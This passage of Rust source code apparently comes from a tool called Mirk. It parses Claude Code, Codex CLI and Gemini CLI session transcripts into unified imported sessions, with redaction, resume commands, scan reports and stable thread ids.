        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content) && !t.content.starts_with(MIRK_CONTEXT_PREFIX))
    {
        return Ok(None);
    }

    // The file name is the session id `claude --resume` wants; `sessionId` values inside a file
    // can belong to the session it was resumed/forked from.
    let session_id = if from_disk && looks_like_uuid(&stem) {
        stem
    } else {
        first_session_id.unwrap_or(stem)
    };
    let title = ai_title
        .or(summary_title)
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Claude Code session".to_string());

    Ok(Some(ImportedAgentSession {
        source: ExternalAgentSource::ClaudeCode,
        resume_cmd: is_safe_resume_id(&session_id).then(|| format!("claude --resume {session_id}")),
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
    }))
}

/// Mirk's own `codex exec` / `gemini -p` runs (with prior turns) start with this preamble; the
/// CLI's own session record of such a run must not come back as a separate chat.
pub const MIRK_CONTEXT_PROMPT_MARKER: &str =
    "Below are the previous conversation turns in this project.";

/// First line of a prompt Mirk sends to a CLI that keeps its own record of the run.
pub const MIRK_PROMPT_TAG: &str = "[Sent from Mirk]";

/// Whether a CLI session was started by Mirk itself (a chat turn, a relay step or a Judge review).
/// Its content already is in the Mirk chat, so importing it would show it twice.
fn is_mirk_run(first_user_text: &str) -> bool {
    [
        MIRK_PROMPT_TAG,
        MIRK_CONTEXT_PROMPT_MARKER,
        "[MIRK SEAMLESS MULTI-AGENT",
        "You are Mirk's read-only Arbiter",
    ]
    .iter()
    .any(|marker| first_user_text.trim_start().starts_with(marker))
}

/// Instruction / environment preambles Codex records as ordinary user messages.
const CODEX_BOILERPLATE_PREFIXES: &[&str] = &[
    "<environment_context>",
    "<user_instructions>",
    "<permissions instructions>",
    "<permissions_instructions>",
    "<collaboration_mode>",
    "<INSTRUCTIONS>",
    "# AGENTS.md instructions",
];

fn is_codex_boilerplate(text: &str) -> bool {
    let t = text.trim_start();
    CODEX_BOILERPLATE_PREFIXES.iter().any(|p| t.starts_with(p))
}

/// Parses an Antigravity or Codex / Gemini JSONL transcript file into a unified `ImportedAgentSession`.
pub fn parse_generic_agent_jsonl_file(
    path: &Path,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading {:?} transcript {:?}", source, path))?;
    parse_generic_agent_jsonl_str(path, &raw, source, default_folder)
}

fn extract_patch_file_paths(text: &str, out: &mut BTreeSet<String>) {
    for line in text.lines() {
        let t = line.trim();
        for prefix in [
            "*** Update File: ",
            "*** Add File: ",
            "*** Delete File: ",
            "*** Move to: ",
        ] {
            if let Some(rest) = t.strip_prefix(prefix) {
                let p = rest.trim();
                if !p.is_empty() {
                    out.insert(p.to_string());
                }
            }
        }
    }
}

fn extract_tool_paths_from_json(val: &Value, out: &mut BTreeSet<String>) {
    match val {
        Value::Object(map) => {
            for k in ["file_path", "path", "target_file", "filepath", "filename"] {
                if let Some(s) = map.get(k).and_then(Value::as_str).map(str::trim) {
                    if !s.is_empty() && !s.starts_with("http://") && !s.starts_with("https://") {
                        out.insert(s.to_string());
                    }
                }
            }
            for k in ["patch", "diff", "input", "cmd", "command"] {
                if let Some(s) = map.get(k).and_then(Value::as_str) {
                    extract_patch_file_paths(s, out);
                }
            }
        }
        Value::String(s) => {
            extract_patch_file_paths(s, out);
            if s.trim_start().starts_with('{') {
                if let Ok(parsed) = serde_json::from_str::<Value>(s) {
                    extract_tool_paths_from_json(&parsed, out);
                }
            }
        }
        _ => {}
    }
}

fn parse_generic_agent_jsonl_str(
    path: &Path,
    raw: &str,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    let mut session_id = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("ext-session")
        .to_string();
    if session_id == "transcript" {
        if let Some(conv_id) = path
            .parent()
            .and_then(|p| p.parent())
            .and_then(|p| p.parent())
            .and_then(|p| p.file_name())
            .and_then(|s| s.to_str())
        {
            session_id = conv_id.to_string();
        }
    }

    let mut folder = default_folder.to_string();
    let mut working_dir: Option<String> = None;
    let mut current_model: Option<String> = None;
    let mut turns = Vec::new();
    let mut event_turns: Vec<ImportedTurn> = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut touched_files = BTreeSet::new();
    let mut subagent_count = 0usize;
    let mut bad_lines = 0usize;
    let mut meta_id_seen = false;
    let mut session_start: Option<String> = None;

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(val) = serde_json::from_str::<Value>(line) else {
            bad_lines += 1;
            continue;
        };

        let outer_type = val.get("type").and_then(Value::as_str).unwrap_or("");
        let inner = val.get("payload").unwrap_or(&val);

        if outer_type == "session_meta" {
            if let Some(sid) = inner
                .get("id")
                .or_else(|| val.get("sessionId"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
            if let Some(m) = inner
                .get("model")
                .or_else(|| inner.get("model_provider"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                current_model = Some(m.to_string());
            }
        } else if outer_type == "turn_context" {
            if let Some(m) = inner
                .get("model")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                current_model = Some(m.to_string());
            }
        } else if !meta_id_seen
            && val.get("type").is_none()
            && val.get("role").is_none()
            && val.get("record_type").is_none()
        {
            // Older Codex rollouts open with a bare `{"id": "...", "timestamp": "..."}` line:
            // that id (not the date-based file name) identifies the session.
            if let Some(sid) = val
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty() && is_safe_resume_id(s))
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
        }
        if session_start.is_none() {
            session_start = val
                .get("timestamp")
                .or_else(|| inner.get("timestamp"))
                .and_then(Value::as_str)
                .map(ToString::to_string);
        }

        if let Some(cwd) = inner
            .get("cwd")
            .or_else(|| val.get("cwd"))
            .or_else(|| val.get("workspace"))
            .and_then(Value::as_str)
        {
            if !cwd.is_empty() {
                working_dir = Some(cwd.to_string());
                if let Some(base) = last_path_segment(cwd) {
                    folder = base;
                }
            }
        }

        let line_ts = val
            .get("timestamp")
            .or_else(|| inner.get("timestamp"))
            .and_then(Value::as_str)
            .map(ToString::to_string)
            .or_else(|| session_start.clone());

        // Capture Codex `response_item` tool calls (`function_call`, `custom_tool_call`, `local_shell_call`, `web_search_call`)
        let inner_type = inner.get("type").and_then(Value::as_str).unwrap_or("");
        match inner_type {
            "function_call" | "custom_tool_call" => {
                let name = inner
                    .get("name")
                    .and_then(Value::as_str)
                    .unwrap_or("tool")
                    .to_string();
                if name.contains("subagent") || name == "spawn_agent" {
                    subagent_count += 1;
                }
                pending_tools.push(name);
                if let Some(args) = inner.get("arguments").or_else(|| inner.get("input")) {
                    extract_tool_paths_from_json(args, &mut touched_files);
                }
                continue;
            }
            "local_shell_call" => {
                pending_tools.push("shell".to_string());
                if let Some(act) = inner.get("action") {
                    extract_tool_paths_from_json(act, &mut touched_files);
                }
                continue;
            }
            "web_search_call" => {
                pending_tools.push("web_search".to_string());
                continue;
            }
            "file_search_call" => {
                pending_tools.push("file_search".to_string());
                continue;
            }
            _ => {}
        }

        // Capture Codex `event_msg` (`user_message` / `agent_message`) as fallback when a stream
        // interrupted before `response_item` flushed or on event-only CLI builds.
        if outer_type == "event_msg" {
            let ev_role = match inner_type {
                "user_message" => Some("user"),
                "agent_message" => Some("assistant"),
                _ => None,
            };
            if let Some(r) = ev_role {
                if let Some(msg_txt) = inner
                    .get("message")
                    .or_else(|| inner.get("text"))
                    .and_then(Value::as_str)
                {
                    let red = redact_sensitive_text(msg_txt);
                    let cleaned = red.trim();
                    if !cleaned.is_empty() && !is_codex_boilerplate(cleaned) {
                        // Coalesce consecutive identical event_msg notifications
                        let dup_last = event_turns
                            .last()
                            .is_some_and(|prev| prev.role == r && prev.content == cleaned);
                        if !dup_last {
                            event_turns.push(ImportedTurn {
                                role: r.to_string(),
                                content: cleaned.to_string(),
                                model_hint: current_model.clone(),
                                tool_actions: Vec::new(),
                                timestamp: line_ts,
                                key: None,
                            });
                        }
                    }
                }
            }
            continue;
        }

        let role = inner
            .get("role")
            .or_else(|| val.get("role"))
            .or_else(|| val.get("author"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let mapped_role = match role {
            "user" | "human" => Some("user"),
            "assistant" | "model" | "agent" => Some("assistant"),
            _ => None,
        };

        if let Some(r) = mapped_role {
            let mut text = inner
                .get("content")
                .or_else(|| val.get("content"))
                .or_else(|| val.get("text"))
                .and_then(Value::as_str)
                .map(redact_sensitive_text)
                .unwrap_or_default();

            if text.is_empty() {
                if let Some(arr) = inner
                    .get("content")
                    .or_else(|| val.get("parts"))
                    .or_else(|| val.get("content"))
                    .and_then(Value::as_array)
                {
                    let collected: Vec<String> = arr
                        .iter()
                        .filter(|p| {
                            !matches!(
                                p.get("type").and_then(Value::as_str),
                                Some("reasoning" | "thinking" | "tool_result")
                            )
                        })
                        .filter_map(|p| p.get("text").and_then(Value::as_str))
                        .map(redact_sensitive_text)
                        .collect();
                    text = collected.join("\n");
                }
            }

            let mut tool_actions = if r == "assistant" {
                std::mem::take(&mut pending_tools)
            } else {
                pending_tools.clear();
                Vec::new()
            };
            if let Some(tool) = val.get("tool_name").and_then(Value::as_str) {
                if tool == "invoke_subagent" {
                    subagent_count += 1;
                }
                tool_actions.push(tool.to_string());
            }
            if let Some(fp) = val.get("target_file").and_then(Value::as_str) {
                touched_files.insert(fp.to_string());
            }

            let cleaned = text.trim();
            if !cleaned.is_empty() && !is_codex_boilerplate(cleaned) {
                let item_key = inner
                    .get("id")
                    .or_else(|| val.get("uuid"))
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                    .map(|id| format!("{}:{id}", source.as_str()));
                turns.push(ImportedTurn {
                    role: r.to_string(),
                    content: cleaned.to_string(),
                    model_hint: inner
                        .get("model")
                        .or_else(|| val.get("model"))
                        .and_then(Value::as_str)
                        .map(ToString::to_string)
                        .or_else(|| (r == "assistant").then(|| current_model.clone()).flatten()),
                    tool_actions: dedup_keep_order(tool_actions),
                    timestamp: line_ts,
                    key: item_key,
                });
            }
        }
    }

    if turns.is_empty() && !event_turns.is_empty() {
        turns = event_turns;
    } else if !event_turns.is_empty() {
        // Recover any trailing interrupted `event_msg` turns not yet committed as `response_item`.
        for ev in event_turns {
            let already_have = turns
                .iter()
                .any(|t| t.role == ev.role && t.content == ev.content);
            if !already_have {
                turns.push(ev);
            }
        }
    }

    if !pending_tools.is_empty() && !turns.is_empty() {
        let tools = dedup_keep_order(pending_tools);
        if let Some(last_asst) = turns.iter_mut().rev().find(|t| t.role == "assistant") {
            let mut merged = std::mem::take(&mut last_asst.tool_actions);
            merged.extend(tools);
            last_asst.tool_actions = dedup_keep_order(merged);
        } else {
            turns.push(ImportedTurn {
                role: "assistant".to_string(),
                content: format!("Tools run: {}", tools.join(", ")),
                model_hint: current_model,
                tool_actions: tools,
                timestamp: session_start,
                key: None,
            });
        }
    }

    if turns.is_empty() {
        return Ok(None);
    }
    if matches!(
        source,
        ExternalAgentSource::CodexCli | ExternalAgentSource::GeminiCli
    ) && turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return Ok(None);
    }

    let title = turns
        .iter()
        .find(|t| t.role == "user")
        .map(|t| title_from_text(&t.content))
        .filter(|t| !t.is_empty())
        .unwrap_or_else(|| format!("{} session", source.display_name()));

    let resume_cmd = match source {
        _ if !is_safe_resume_id(&session_id) => None,
        ExternalAgentSource::CodexCli => Some(format!("codex resume {session_id}")),
        ExternalAgentSource::ClaudeCode => Some(format!("claude --resume {session_id}")),
        ExternalAgentSource::GeminiCli => Some(format!("gemini --resume {session_id}")),
        _ => None,
    };

    Ok(Some(ImportedAgentSession {
        source,
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
    }))
}

/// Loads `~/.gemini/projects.json` (`{"projects": {"/abs/path": "slug"}}`) into `slug -> /abs/path`.
fn load_gemini_projects_map(gemini_home: &Path) -> HashMap<String, String> {
    let mut map = HashMap::new();
    let p = gemini_home.join("projects.json");
    let Ok(raw) = std::fs::read_to_string(p) else {
        return map;
    };
    let Ok(val) = serde_json::from_str::<Value>(&raw) else {
        return map;
    };
    if let Some(obj) = val.get("projects").and_then(Value::as_object) {
        for (abs_path, slug_val) in obj {
            if let Some(slug) = slug_val.as_str().map(str::trim).filter(|s| !s.is_empty()) {
                if !abs_path.trim().is_empty() {
                    map.insert(slug.to_string(), abs_path.trim().to_string());
                }
            }
        }
    }
    map
}

/// Resolves `(folder, working_dir)` for a Gemini CLI transcript under `<tmp>/<slug>/chats/session-*`
/// by checking `<tmp>/<slug>/.project_root` first and `~/.gemini/projects.json` second.
fn resolve_gemini_project_context(
    transcript_path: &Path,
    projects_map: Option<&HashMap<String, String>>,
) -> (String, Option<String>) {
    // Walk up 1..=2 directories (`chats/` -> `<slug>/`) looking for `.project_root`.
    let mut cur = transcript_path.parent();
    for _ in 0..2 {
        let Some(dir) = cur else { break };
        let marker = dir.join(".project_root");
        if let Ok(root_raw) = std::fs::read_to_string(&marker) {
            let root = root_raw.trim();
            if !root.is_empty() {
                let folder = last_path_segment(root).unwrap_or_else(|| GEMINI_FOLDER.to_string());
                return (folder, Some(root.to_string()));
            }
        }
        if let Some(slug) = dir.file_name().and_then(|s| s.to_str()) {
            if let Some(abs) = projects_map.and_then(|m| m.get(slug)) {
                let folder = last_path_segment(abs).unwrap_or_else(|| GEMINI_FOLDER.to_string());
                return (folder, Some(abs.clone()));
            }
        }
        cur = dir.parent();
    }
    (GEMINI_FOLDER.to_string(), None)
}

fn gemini_messages_to_turns(
    msgs: &[Value],
    session_start: &Option<String>,
    touched_files: &mut BTreeSet<String>,
) -> Vec<ImportedTurn> {
    let mut turns = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut pending_model: Option<String> = None;

    for m in msgs {
        let kind = m
            .get("type")
            .or_else(|| m.get("role"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let role = match kind {
            "user" | "human" => "user",
            "gemini" | "assistant" | "model" => "assistant",
            _ => continue,
        };
        let content = m
            .get("content")
            .and_then(|c| {
                c.as_str().map(ToString::to_string).or_else(|| {
                    c.as_array().map(|arr| {
                        arr.iter()
                            .filter_map(|p| {
                                p.as_str().or_else(|| p.get("text").and_then(Value::as_str))
                            })
                            .collect::<Vec<_>>()
                            .join("\n")
                    })
                })
            })
            .unwrap_or_default();

        let mut tool_actions: Vec<String> = Vec::new();
        if let Some(calls) = m.get("toolCalls").and_then(Value::as_array) {
            for call in calls {
                if let Some(name) = call
                    .get("name")
                    .or_else(|| call.get("displayName"))
                    .and_then(Value::as_str)
                {
                    tool_actions.push(name.to_string());
                }
                if let Some(args) = call.get("args").or_else(|| call.get("input")) {
                    extract_tool_paths_from_json(args, touched_files);
                }
            }
        }

        let model_hint = m
            .get("model")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);

        if content.trim().is_empty() {
            if role == "assistant" {
                pending_tools.append(&mut tool_actions);
                if pending_model.is_none() {
                    pending_model = model_hint;
                }
            }
            continue;
        }
        if role == "assistant" {
            let mut all = std::mem::take(&mut pending_tools);
            all.append(&mut tool_actions);
            tool_actions = dedup_keep_order(all);
        } else {
            pending_tools.clear();
            pending_model = None;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(content.trim()),
            model_hint: model_hint.or_else(|| pending_model.take()),
            tool_actions,
            timestamp: m
                .get("timestamp")
                .and_then(Value::as_str)
                .map(ToString::to_string)
                .or_else(|| session_start.clone()),
            key: m
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("gm:{id}")),
        });
    }

    if !pending_tools.is_empty() {
        let tools = dedup_keep_order(pending_tools);
        turns.push(ImportedTurn {
            role: "assistant".to_string(),
            content: format!("Tools run: {}", tools.join(", ")),
            model_hint: pending_model,
            tool_actions: tools,
            timestamp: session_start.clone(),
            key: None,
        });
    }

    turns
}

/// Parses a Gemini CLI v0.45–v0.65+ append-only `.jsonl` transcript (`ChatRecordingService` format),
/// replaying in-place message `id` updates, `$set`/`$patch` metadata updates, and `$rewindTo` rewinds,
/// while filtering out `kind == "subagent"` internal transcripts.
pub fn parse_gemini_cli_jsonl_file(path: &Path) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading Gemini CLI JSONL transcript {:?}", path))?;
    parse_gemini_cli_jsonl_str(path, &raw, None, true)
}

fn parse_gemini_cli_jsonl_str(
    path: &Path,
    raw: &str,
    projects_map: Option<&HashMap<String, String>>,
    from_disk: bool,
) -> Result<Option<ImportedAgentSession>> {
    let mut bad_lines = 0usize;
    let mut session_id: Option<String> = None;
    let mut session_start: Option<String> = None;
    let mut summary_title: Option<String> = None;
    let mut saw_gemini_schema = false;

    // Ordered message timeline supporting O(1) in-place updates when Gemini CLI re-appends an `id`
    // and clean suffix truncation on `{"$rewindTo": "<messageId>"}`.
    let mut ordered_ids: Vec<String> = Vec::new();
    let mut msg_by_id: HashMap<String, Value> = HashMap::new();
    let mut anon_counter = 0usize;

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(val) = serde_json::from_str::<Value>(line) else {
            bad_lines += 1;
            continue;
        };

        // 1. Rewind operation: `{"$rewindTo": "<messageId>"}` removes `<messageId>` and all later messages.
        if let Some(rewind_id) = val.get("$rewindTo").and_then(Value::as_str) {
            saw_gemini_schema = true;
            if let Some(pos) = ordered_ids.iter().position(|id| id == rewind_id) {
                for removed in ordered_ids.drain(pos..) {
                    msg_by_id.remove(&removed);
                }
            }
            continue;
        }

        // 2. Metadata patch operations: `{"$set": {...}}` / `{"$patch": {...}}`
        if let Some(set_obj) = val.get("$set").or_else(|| val.get("$patch")) {
            saw_gemini_schema = true;
            if let Some(s) = set_obj
                .get("summary")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                summary_title = Some(s.chars().take(80).collect());
            }
            continue;
        }

        // 3. Header / metadata fields (`sessionId`, `projectHash`, `startTime`, `kind`, `summary`)
        if let Some(kind) = val.get("kind").and_then(Value::as_str) {
            saw_gemini_schema = true;
            if kind == "subagent" {
                return Ok(None);
            }
        }
        if val.get("projectHash").is_some() {
            saw_gemini_schema = true;
        }
        if let Some(sid) = val
            .get("sessionId")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            if session_id.is_none() {
                session_id = Some(sid.to_string());
            }
        }
        if session_start.is_none() {
            session_start = val
                .get("startTime")
                .and_then(Value::as_str)
                .map(ToString::to_string);
        }
        if let Some(s) = val
            .get("summary")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            summary_title = Some(s.chars().take(80).collect());
        }

        // 4. Message record (`type: "user" | "gemini" | "info" | ...`)
        if let Some(rec_type) = val.get("type").and_then(Value::as_str) {
            if matches!(rec_type, "user" | "gemini" | "info" | "warning" | "error") {
                if rec_type == "gemini" || val.get("toolCalls").is_some() {
                    saw_gemini_schema = true;
                }
                let id = val
                    .get("id")
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                    .map(ToString::to_string)
                    .unwrap_or_else(|| {
                        anon_counter += 1;
                        format!("__anon_{anon_counter}")
                    });
                if !msg_by_id.contains_key(&id) {
                    ordered_ids.push(id.clone());
                }
                msg_by_id.insert(id, val);
            }
        }
    }

    if !saw_gemini_schema && msg_by_id.is_empty() {
        return Ok(None);
    }

    let timeline: Vec<Value> = ordered_ids
        .into_iter()
        .filter_map(|id| msg_by_id.remove(&id))
        .collect();
    let mut touched_files = BTreeSet::new();
    let turns = gemini_messages_to_turns(&timeline, &session_start, &mut touched_files);
    if turns.is_empty() {
        return Ok(None);
    }
    if turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return Ok(None);
    }

    let sid = session_id
        .or_else(|| {
            path.file_stem()
                .and_then(|s| s.to_str())
                .map(ToString::to_string)
        })
        .unwrap_or_else(|| "gemini-session".to_string());
    let (folder, working_dir) = if from_disk {
        resolve_gemini_project_context(path, projects_map)
    } else {
        (GEMINI_FOLDER.to_string(), None)
    };
    let title = summary_title
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Gemini CLI session".to_string());
    let resume_cmd = is_safe_resume_id(&sid).then(|| format!("gemini --resume {sid}"));

    Ok(Some(ImportedAgentSession {
        source: ExternalAgentSource::GeminiCli,
        external_session_id: sid,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count: 0,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
    }))
}

fn parse_gemini_cli_json_file_with_map(
    path: &Path,
    projects_map: Option<&HashMap<String, String>>,
) -> Option<ImportedAgentSession> {
    let raw = read_transcript_lossy(path).ok()?;
    let val: Value = serde_json::from_str(&raw).ok()?;
    if val.get("kind").and_then(Value::as_str) == Some("subagent") {
        return None;
    }
    let msgs = val.get("messages")?.as_array()?;
    let session_start = val
        .get("startTime")
        .and_then(Value::as_str)
        .map(ToString::to_string);
    let mut touched_files = BTreeSet::new();
    let turns = gemini_messages_to_turns(msgs, &session_start, &mut touched_files);
    if turns.is_empty() {
        return None;
    }
    if turns
        .iter()
        .find(|t| t.role == "user")
        .is_some_and(|t| is_mirk_run(&t.content))
    {
        return None;
    }
    let session_id = val
        .get("sessionId")
        .and_then(Value::as_str)
        .map(ToString::to_string)
        .or_else(|| {
            path.file_stem()
                .and_then(|s| s.to_str())
                .map(ToString::to_string)
        })
        .unwrap_or_else(|| "gemini-session".to_string());
    let summary = val
        .get("summary")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(80).collect::<String>());
    let title = summary
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Gemini CLI session".to_string());
    let (folder, working_dir) = resolve_gemini_project_context(path, projects_map);
    let resume_cmd =
        is_safe_resume_id(&session_id).then(|| format!("gemini --resume {session_id}"));
    Some(ImportedAgentSession {
        source: ExternalAgentSource::GeminiCli,
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        resume_cmd,
        subagent_count: 0,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines: 0,
    })
}

#[cfg(test)]
fn parse_gemini_cli_json_file(path: &Path) -> Option<ImportedAgentSession> {
    parse_gemini_cli_json_file_with_map(path, None)
}

/// Default folder label when a Gemini CLI transcript has no `.project_root` or `projects.json` entry.
const GEMINI_FOLDER: &str = "Gemini CLI";

/// Counters describing one scan, so the UI can say what was (not) imported instead of silently
/// dropping files.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct ScanReport {
    /// Transcript files considered after filtering sub-agent / duplicate files.
    pub scanned_files: usize,
    /// Sub-agent and `transcript_full` files that were filtered out (not conversations).
    pub skipped_subagent_files: usize,
    /// Files that could not be read or contained no conversation.
    pub unreadable_or_empty_files: usize,
    /// Malformed JSON lines skipped inside parsed transcripts.
    pub bad_lines: usize,
    /// Files left out because of the per-root limit (the OLDEST ones, by modification time).
    pub truncated_by_limit: usize,
    /// Where each history source was looked for and what was found there.
    #[serde(default)]
    pub sources: Vec<SourceScan>,
}

/// One history location checked during a scan (shown in the Sync panel).
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
pub struct SourceScan {
    /// `claude_code`, `codex_cli`, ...
    pub source: String,
    /// Human name ("Claude Code").
    pub label: String,
    /// The folder that was checked.
    pub path: String,
    /// The folder exists.
    pub found: bool,
    /// Conversations read from it in this scan.
    pub sessions: usize,
}

impl ScanReport {
    pub fn merge(&mut self, other: &ScanReport) {
        self.scanned_files += other.scanned_files;
        self.skipped_subagent_files += other.skipped_subagent_files;
        self.unreadable_or_empty_files += other.unreadable_or_empty_files;
        self.bad_lines += other.bad_lines;
        self.truncated_by_limit += other.truncated_by_limit;
        self.sources.extend(other.sources.iter().cloned());
    }

    /// Records one checked location; repeated locations of a source are summed.
    pub fn note_source(
        &mut self,
        src: ExternalAgentSource,
        path: &Path,
        found: bool,
        sessions: usize,
    ) {
        let mut path = path.to_string_lossy().to_string();
        if cfg!(windows) && !path.contains("://") {
            // Roots are built with `join("a/b")`; show one separator style (`C:\x/y` looks broken).
            // Cloud sources (`jules://sessions`) are addresses, not folders.
            path = path.replace('/', "\\");
        }
        if let Some(e) = self
            .sources
            .iter_mut()
            .find(|e| e.source == src.as_str() && e.path == path)
        {
            e.found |= found;
            e.sessions += sessions;
            return;
        }
        self.sources.push(SourceScan {
            source: src.as_str().to_string(),
            label: src.display_name().to_string(),
            path,
            found,
            sessions,
        });
    }
}

/// Default cap of transcript files per scanned root (newest first). Override with
/// `MIRK_IMPORT_MAX_FILES`.
pub const DEFAULT_MAX_FILES_PER_ROOT: usize = 2000;

fn max_files_per_root() -> usize {
    std::env::var("MIRK_IMPORT_MAX_FILES")
        .ok()
        .and_then(|v| v.trim().parse::<usize>().ok())
        .filter(|n| *n > 0)
        .unwrap_or(DEFAULT_MAX_FILES_PER_ROOT)
}

fn file_mtime(path: &Path) -> std::time::SystemTime {
    std::fs::metadata(path)
        .and_then(|m| m.modified())
        .unwrap_or(std::time::UNIX_EPOCH)
}

/// Newest first; ties broken by path so the order is deterministic.
fn sort_newest_first(files: &mut [(PathBuf, std::time::SystemTime)]) {
    files.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
}

fn mtime_rfc3339(t: std::time::SystemTime) -> Option<String> {
    (t != std::time::UNIX_EPOCH).then(|| chrono::DateTime::<chrono::Utc>::from(t).to_rfc3339())
}

/// Normalises a transcript timestamp to UTC RFC 3339 (lexicographically sortable); `None` when it
/// does not parse.
pub fn normalize_timestamp(ts: &str) -> Option<String> {
    chrono::DateTime::parse_from_rfc3339(ts.trim())
        .ok()
        .map(|d| d.with_timezone(&chrono::Utc).to_rfc3339())
}

impl ImportedAgentSession {
    /// Collision-free thread id: derived from the FULL source + session id (never a truncated
    /// prefix, which made distinct sessions with a common prefix overwrite each other).
    pub fn stable_thread_id(&self) -> String {
        let digest = sha2::Sha256::digest(
            format!("{}:{}", self.source.as_str(), self.external_session_id).as_bytes(),
        );
        format!("th-ext-{}", &hex::encode(digest)[..24])
    }

    /// Gives every turn without a source key a content-derived one (`h:<hash>:<n>`, `n` counting
    /// identical turns), so re-importing the same transcript never duplicates messages.
    pub fn assign_missing_keys(&mut self) {
        let mut seen: HashMap<String, usize> = HashMap::new();
        for t in &mut self.turns {
            if t.key.is_none() {
                let h = hex::encode(sha2::Sha256::digest(
                    format!("{}\n{}", t.role, t.content).as_bytes(),
                ));
                let n = seen.entry(h.clone()).or_insert(0);
                t.key = Some(format!("h:{}:{n}", &h[..20]));
                *n += 1;
            }
        }
    }

    /// Fills turns lacking a timestamp (Gemini/Cursor/old Codex files) with the file's
    /// modification time, so a session sorts by when it was last active rather than imported.
    fn fill_missing_timestamps(&mut self, fallback: Option<&str>) {
        let Some(fb) = fallback else { return };
        for t in &mut self.turns {
            if t.timestamp
                .as_deref()
                .and_then(normalize_timestamp)
                .is_none()
            {
                t.timestamp = Some(fb.to_string());
            }
        }
    }
}

/// Which reader a transcript file needs.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TranscriptParser {
    Jsonl(ExternalAgentSource),
    /// Claude Desktop Cowork log. It only holds the messages: the manifest names the session.
    CoworkAudit,
}

/// Tells whether a transcript changed since it was read, without opening it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct FileStamp {
    mtime: std::time::SystemTime,
    len: u64,
    parser: TranscriptParser,
    /// What shapes the result from outside the file (sub-agent count, project folder, manifest).
    context: String,
}

/// A transcript file as one scan saw it.
#[derive(Debug, Clone)]
struct TranscriptFile {
    path: PathBuf,
    /// Taken BEFORE reading: a file that grows meanwhile no longer matches it and is read again
    /// by the next scan. `None` when the file could not be looked at.
    stamp: Option<FileStamp>,
    parser: TranscriptParser,
    /// Given to turns without a time / a model of their own.
    fallback_time: Option<String>,
    fallback_model: Option<String>,
}

impl TranscriptFile {
    fn new(path: PathBuf, parser: TranscriptParser, context: String) -> Self {
        let stamp = std::fs::metadata(&path).ok().and_then(|m| {
            Some(FileStamp {
                mtime: m.modified().ok()?,
                len: m.len(),
                parser,
                context,
            })
        });
        Self {
            fallback_time: stamp.as_ref().and_then(|s| mtime_rfc3339(s.mtime)),
            fallback_model: None,
            path,
            stamp,
            parser,
        }
    }

    /// Reads and parses the whole file. `Ok(None)`: it holds no conversation.
    fn read(
        &self,
        gemini_projects: Option<&HashMap<String, String>>,
    ) -> Result<Option<ImportedAgentSession>> {
        let path = &self.path;
        let parsed = match self.parser {
            TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode) => {
                parse_claude_code_jsonl_file(path)?
            }
            TranscriptParser::Jsonl(src) => {
                let raw = read_transcript_lossy(path)
